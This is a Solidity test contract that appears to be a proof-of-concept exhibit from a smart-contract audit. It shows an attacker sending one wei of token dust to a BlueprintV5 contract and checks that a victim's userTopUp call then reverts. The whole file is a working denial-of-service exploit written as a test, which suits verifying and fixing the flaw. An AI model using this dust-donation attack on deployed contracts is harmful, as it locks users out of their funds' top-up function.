// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9117_L07_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Admin enables payment token and sets costs (normal setup)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Attacker donates 1 wei dust directly to BlueprintV5
        address attacker = address(0xBEEF);
        _attacker(attacker);
        mockToken.mint(attacker, 1);
        vm.prank(attacker);
        mockToken.transfer(address(blueprint), 1);

        // Victim sets up normal approval
        address victim = address(0xCAFE);
        _victim(victim);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Claim: dust causes userTopUp to revert (bricked).
        // If it succeeds, the vulnerability does not exist and this test fails.
        vm.prank(victim);
        vm.expectRevert();
        blueprint.userTopUp(address(mockToken), 100e18);
    }
}
